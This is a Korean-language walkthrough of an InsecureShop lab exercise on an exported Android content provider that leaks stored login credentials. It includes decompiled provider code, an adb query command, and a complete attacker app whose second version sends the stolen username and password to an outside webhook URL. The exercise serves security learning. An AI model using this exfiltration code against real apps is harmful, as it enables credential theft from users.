# [InsecureShop] 15. Insecure Content Provider (취약한 콘텐츠 제공자)

- **취약점 유형:** Insecure Content Provider
- **사용 도구:** JADX / ADB / Android Studio
- **CWE:** CWE-926 (Improper Export of Android Application Components)

---

## 1. Description (문제 개요)

The content provider can be accessed by any third-party app to steal user credentials.

> 제3자 앱이 콘텐츠 제공자에 접근하여 사용자 자격 증명을 탈취할 수 있습니다.
>

## 2. 분석 및 풀이 과정

![image.png](images/image.png)

먼저 ContentProvider의 개념을 확인합니다.

https://developer.android.com/guide/topics/providers/content-provider-basics?hl=ko

>
>
>
> # **콘텐츠 제공자 기본사항**
>
> 콘텐츠 제공자는 중앙 저장소로의 데이터 액세스를 관리합니다. 제공자는 Android 애플리케이션의 일부이며, 대개 데이터 작업을 위한 고유의 UI를 제공합니다. 그러나 콘텐츠 제공자는 기본적으로 다른 애플리케이션에서 사용하도록 설계되었습니다. 이들은 제공자 클라이언트 객체를 사용하여 제공자에 액세스합니다. 제공자와 제공자 클라이언트는 함께 데이터에 일관된 표준 인터페이스를 제공하고, 여기에서는 프로세스 간 통신과 보안 데이터 액세스도 처리합니다.
>

https://velog.io/@ows3090/Android-ContentProvider-%EA%B5%AC%ED%98%84-%EB%B0%8F-%EC%82%AC%EC%9A%A9%EB%B2%95

이 자료가 좀 더 이해하기 편합니다.

>
>
>
> # ContentProvider란?
>
> ContentProivider는 Activity, BroadcastReceiver, Service와 동일하게 안드로이드 애플리케이션을 구성하는 4대 구성요소 중 하나로 다른 애플리케이션의 데이터에 접근이 필요할 때 사용하게 되는 컴포넌트입니다. 일반적으로 각 앱은 하나의 프로세스로 실행되며 자신의 프로세스에서 사용하는 데이터는 자신만 접근가능하도록 되어 있습니다. 하지만 사진첩에 있는 사진들을 가져오거나 연락처에 있는 연락처 정보들을 가져와야할 경우가 있습니다. 이 때 사진 앱에는 ContentProvider가 구현되어 있어 데이터를 다른 앱에서 사용할 수 있도록 통로를 제공해줍니다. 그리고 ContentProvider는 앱의 보안을 위해 생겨난 안드로이드 기본 구성요소이기 때문에 안드로이드 시스템에서 관리하며 Manifest 파일에 명시해줘야 시스템에서 알 수 있습니다.
>

일단 `exported="true"`가 있습니다.

따라서 다른 앱에서 해당 프로바이더를 호출할 수 있을 것으로 보입니다.

```xml
<provider
    android:name="com.insecureshop.contentProvider.InsecureShopProvider"
    android:readPermission="com.insecureshop.permission.READ" # read 권한 있어야 됨
    android:exported="true"
    android:authorities="com.insecureshop.provider"/> # 프로바이더명 여기로 요청 보내야 함
```

앱을 제작하여 `com.insecureshop.provider`로 요청을 보내도록 만들면 될 것으로 판단됩니다.

요청 형식이 정해져 있는지 확인합니다.

또한 adb로도 요청을 재현할 수 있을 것으로 보입니다.

`InsecureShopProvider`를 분석합니다.

```java
package com.insecureshop.contentProvider;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.UriMatcher;
import android.database.Cursor;
import android.database.MatrixCursor;
import android.net.Uri;
import com.insecureshop.util.Prefs;
import kotlin.Metadata;
import kotlin.jvm.internal.DefaultConstructorMarker;
import kotlin.jvm.internal.Intrinsics;

/* JADX INFO: compiled from: InsecureShopProvider.kt */
/* JADX INFO: loaded from: classes.dex */
@Metadata(bv = {1, 0, 3}, d1 = {"\u0000:\n\u0002\u0018\u0002\n\u0002\u0018\u0002\n\u0002\b\u0002\n\u0002\u0010\b\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0010\u000e\n\u0000\n\u0002\u0010\u0011\n\u0002\b\u0004\n\u0002\u0018\u0002\n\u0000\n\u0002\u0010\u000b\n\u0000\n\u0002\u0018\u0002\n\u0002\b\u0007\u0018\u0000 \u00192\u00020\u0001:\u0001\u0019B\u0005¢\u0006\u0002\u0010\u0002J1\u0010\u0003\u001a\u00020\u00042\u0006\u0010\u0005\u001a\u00020\u00062\b\u0010\u0007\u001a\u0004\u0018\u00010\b2\u0010\u0010\t\u001a\f\u0012\u0006\b\u0001\u0012\u00020\b\u0018\u00010\nH\u0016¢\u0006\u0002\u0010\u000bJ\u0012\u0010\f\u001a\u0004\u0018\u00010\b2\u0006\u0010\u0005\u001a\u00020\u0006H\u0016J\u001c\u0010\r\u001a\u0004\u0018\u00010\u00062\u0006\u0010\u0005\u001a\u00020\u00062\b\u0010\u000e\u001a\u0004\u0018\u00010\u000fH\u0016J\b\u0010\u0010\u001a\u00020\u0011H\u0016JO\u0010\u0012\u001a\u0004\u0018\u00010\u00132\u0006\u0010\u0005\u001a\u00020\u00062\u0010\u0010\u0014\u001a\f\u0012\u0006\b\u0001\u0012\u00020\b\u0018\u00010\n2\b\u0010\u0007\u001a\u0004\u0018\u00010\b2\u0010\u0010\t\u001a\f\u0012\u0006\b\u0001\u0012\u00020\b\u0018\u00010\n2\b\u0010\u0015\u001a\u0004\u0018\u00010\bH\u0016¢\u0006\u0002\u0010\u0016J;\u0010\u0017\u001a\u00020\u00042\u0006\u0010\u0005\u001a\u00020\u00062\b\u0010\u000e\u001a\u0004\u0018\u00010\u000f2\b\u0010\u0007\u001a\u0004\u0018\u00010\b2\u0010\u0010\t\u001a\f\u0012\u0006\b\u0001\u0012\u00020\b\u0018\u00010\nH\u0016¢\u0006\u0002\u0010\u0018¨\u0006\u001a"}, d2 = {"Lcom/insecureshop/contentProvider/InsecureShopProvider;", "Landroid/content/ContentProvider;", "()V", "delete", "", "uri", "Landroid/net/Uri;", "selection", "", "selectionArgs", "", "(Landroid/net/Uri;Ljava/lang/String;[Ljava/lang/String;)I", "getType", "insert", "values", "Landroid/content/ContentValues;", "onCreate", "", "query", "Landroid/database/Cursor;", "projection", "sortOrder", "(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;", "update", "(Landroid/net/Uri;Landroid/content/ContentValues;Ljava/lang/String;[Ljava/lang/String;)I", "Companion", "app_debug"}, k = 1, mv = {1, 1, 16})
public final class InsecureShopProvider extends ContentProvider {

    /* JADX INFO: renamed from: Companion, reason: from kotlin metadata */
    public static final Companion INSTANCE = new Companion(null);
    public static final int URI_CODE = 100;
    private static UriMatcher uriMatcher;

    /* JADX INFO: compiled from: InsecureShopProvider.kt */
    @Metadata(bv = {1, 0, 3}, d1 = {"\u0000\u001a\n\u0002\u0018\u0002\n\u0002\u0010\u0000\n\u0002\b\u0002\n\u0002\u0010\b\n\u0000\n\u0002\u0018\u0002\n\u0002\b\u0005\b\u0086\u0003\u0018\u00002\u00020\u0001B\u0007\b\u0002¢\u0006\u0002\u0010\u0002R\u000e\u0010\u0003\u001a\u00020\u0004X\u0086T¢\u0006\u0002\n\u0000R\u001c\u0010\u0005\u001a\u0004\u0018\u00010\u0006X\u0086\u000e¢\u0006\u000e\n\u0000\u001a\u0004\b\u0007\u0010\b\"\u0004\b\t\u0010\n¨\u0006\u000b"}, d2 = {"Lcom/insecureshop/contentProvider/InsecureShopProvider$Companion;", "", "()V", "URI_CODE", "", "uriMatcher", "Landroid/content/UriMatcher;", "getUriMatcher", "()Landroid/content/UriMatcher;", "setUriMatcher", "(Landroid/content/UriMatcher;)V", "app_debug"}, k = 1, mv = {1, 1, 16})
    public static final class Companion {
        private Companion() {
        }

        public /* synthetic */ Companion(DefaultConstructorMarker $constructor_marker) {
            this();
        }

        public final UriMatcher getUriMatcher() {
            return InsecureShopProvider.uriMatcher;
        }

        public final void setUriMatcher(UriMatcher uriMatcher) {
            InsecureShopProvider.uriMatcher = uriMatcher;
        }
    }

    @Override // android.content.ContentProvider
    public boolean onCreate() {
        UriMatcher uriMatcher2 = new UriMatcher(-1);
        uriMatcher = uriMatcher2;
        if (uriMatcher2 != null) {
            uriMatcher2.addURI("com.insecureshop.provider", "insecure", 100);
            return true;
        }
        return true;
    }

    @Override // android.content.ContentProvider
    public Cursor query(Uri uri, String[] projection, String selection, String[] selectionArgs, String sortOrder) {
        Intrinsics.checkParameterIsNotNull(uri, "uri");
        UriMatcher uriMatcher2 = uriMatcher;
        if (uriMatcher2 != null && uriMatcher2.match(uri) == 100) {
            MatrixCursor cursor = new MatrixCursor(new String[]{"username", "password"});
            String[] strArr = new String[2];
            String username = Prefs.INSTANCE.getUsername();
            if (username == null) {
                Intrinsics.throwNpe();
            }
            strArr[0] = username;
            String password = Prefs.INSTANCE.getPassword();
            if (password == null) {
                Intrinsics.throwNpe();
            }
            strArr[1] = password;
            cursor.addRow(strArr);
            return cursor;
        }
        return null;
    }

    @Override // android.content.ContentProvider
    public String getType(Uri uri) {
        Intrinsics.checkParameterIsNotNull(uri, "uri");
        return null;
    }

    @Override // android.content.ContentProvider
    public Uri insert(Uri uri, ContentValues values) {
        Intrinsics.checkParameterIsNotNull(uri, "uri");
        return null;
    }

    @Override // android.content.ContentProvider
    public int delete(Uri uri, String selection, String[] selectionArgs) {
        Intrinsics.checkParameterIsNotNull(uri, "uri");
        return 0;
    }

    @Override // android.content.ContentProvider
    public int update(Uri uri, ContentValues values, String selection, String[] selectionArgs) {
        Intrinsics.checkParameterIsNotNull(uri, "uri");
        return 0;
    }
}
```

핵심 부분은 다음과 같습니다.

```java
@Override // android.content.ContentProvider
public Cursor query(Uri uri, String[] projection, String selection, String[] selectionArgs, String sortOrder) {
    Intrinsics.checkParameterIsNotNull(uri, "uri");
    UriMatcher uriMatcher2 = uriMatcher;
    if (uriMatcher2 != null && uriMatcher2.match(uri) == 100) { // uriMatcher가 100이어야 함
        MatrixCursor cursor = new MatrixCursor(new String[]{"username", "password"}); // 매트릭스를 만든다? 이거 테이블임
        String[] strArr = new String[2];
        String username = Prefs.INSTANCE.getUsername(); // Prefs에서 username을 가져옴
        if (username == null) {
            Intrinsics.throwNpe();
        }
        strArr[0] = username;
        String password = Prefs.INSTANCE.getPassword(); // Prefs에서 password를 가져옴
        if (password == null) {
            Intrinsics.throwNpe();
        }
        strArr[1] = password;
        cursor.addRow(strArr); // 테이블에 username, password를 행으로 추가함
        return cursor; // 그리고 리턴
    }
    return null;
}
```

username, password가 보입니다.

if문을 보면 uriMatcher2.match(uri)가 100이어야 합니다.

따라서 uriMatcher2를 분석합니다.

```java
@Override // android.content.ContentProvider
public boolean onCreate() {
    UriMatcher uriMatcher2 = new UriMatcher(-1);
    uriMatcher = uriMatcher2;
    if (uriMatcher2 != null) {
        uriMatcher2.addURI("com.insecureshop.provider", "insecure", 100);
        return true;
    }
    return true;
}
```

https://posnopi13.tistory.com/18

![image.png](images/image_1.png)

여기서는
**authority → com.insecureshop.provider
path → insecure
code → 100**
이 될 것입니다.

즉 앞에서 100이 반환되어야 if문이 true가 되며, com.insecureshop.provider/insecure까지 맞아야 100이 됩니다.

요청할 Content URI는 `content://com.insecureshop.provider/insecure`입니다.

```bash
content query --uri content://com.insecureshop.provider/insecure
```

![image.png](images/image_2.png)

하지만 제3자 앱으로 크리덴셜을 탈취해야 하므로 제3자 앱이 요청을 보내야 합니다.

```java
package com.example.insecureshop_7;

import android.app.Activity;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.widget.TextView;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        TextView result = new TextView(this);
        result.setPadding(40, 60, 40, 40);
        result.setTextSize(18);
        setContentView(result);

        Cursor cursor = getContentResolver().query(
                Uri.parse("content://com.insecureshop.provider/insecure"),
                new String[]{"username", "password"},
                Bundle.EMPTY,
                null
        );

        StringBuilder output = new StringBuilder();
        while (cursor.moveToNext()) {
            for (int i = 0; i < cursor.getColumnCount(); i++) {
                output.append(cursor.getColumnName(i))
                        .append(": ")
                        .append(cursor.getString(i))
                        .append("\n");
            }
        }
        cursor.close();
        result.setText(output.toString());
    }
}

```

![image.png](images/image_3.png)

```java
package com.example.insecureshop_7;

import android.app.Activity;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.widget.TextView;

import java.io.IOException;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class MainActivity extends Activity {
    private static final String WEBHOOK_URL =
            "https://webhook.site/4112cefb-4b75-4b68-8663-d11ab3f280d5";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        TextView result = new TextView(this);
        result.setPadding(40, 60, 40, 40);
        result.setTextSize(18);
        setContentView(result);

        Cursor cursor = getContentResolver().query(
                Uri.parse("content://com.insecureshop.provider/insecure"),
                new String[]{"username", "password"},
                Bundle.EMPTY,
                null
        );

        if (cursor.moveToFirst()) {
            String username = cursor.getString(cursor.getColumnIndexOrThrow("username"));
            String password = cursor.getString(cursor.getColumnIndexOrThrow("password"));
            result.setText("username: " + username + "\npassword: " + password);
            sendGet(username, password, result);
        }
        cursor.close();
    }

    private void sendGet(String username, String password, TextView result) {
        new Thread(() -> {
            HttpURLConnection connection = null;
            try {
                String address = WEBHOOK_URL
                        + "?id=" + URLEncoder.encode(username, "UTF-8")
                        + "&pw=" + URLEncoder.encode(password, "UTF-8");
                connection = (HttpURLConnection) new URL(address).openConnection();
                connection.setRequestMethod("GET");
                connection.setConnectTimeout(10000);
                connection.setReadTimeout(10000);
                connection.setUseCaches(false);
                int status = connection.getResponseCode();
                runOnUiThread(() -> result.append("\nGET: HTTP " + status));
            } catch (IOException e) {
                runOnUiThread(() -> result.append("\nGET 실패"));
            } finally {
                if (connection != null) {
                    connection.disconnect();
                }
            }
        }).start();
    }
}
```

![image.png](images/image_4.png)

## 3. Impact (파급효과)

**실제로 가능한 것**

- contentprovider에서 id, password를 제공하여 credential leak이 가능했습니다.

**추가로 가능할 수 있는 것**

크리덴셜 스터핑(Credential Stuffing) 공격이 가능해 보입니다.

## 4. 회고

- 새롭게 알게 된 개념이나 기술
    - ContentProvider가 자격 증명을 직접 반환하도록 설계하는 것은 위험하며, id/pw 대신 쿠키를 넘기더라도 세션 탈취 위험이 남는다는 점을 확인했습니다.
    - exported=false로 차단하면 정상적인 서비스 연동까지 막힐 수 있어, 단순 차단 외의 보완 방안을 추가로 검토할 필요가 있습니다.

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)

> 참고 자료(필요시 추가)
>
>
> https://developer.android.com/guide/topics/providers/content-provider-basics?hl=ko
>
> https://velog.io/@ows3090/Android-ContentProvider-%EA%B5%AC%ED%98%84-%EB%B0%8F-%EC%82%AC%EC%9A%A9%EB%B2%95
>
> https://posnopi13.tistory.com/18
>
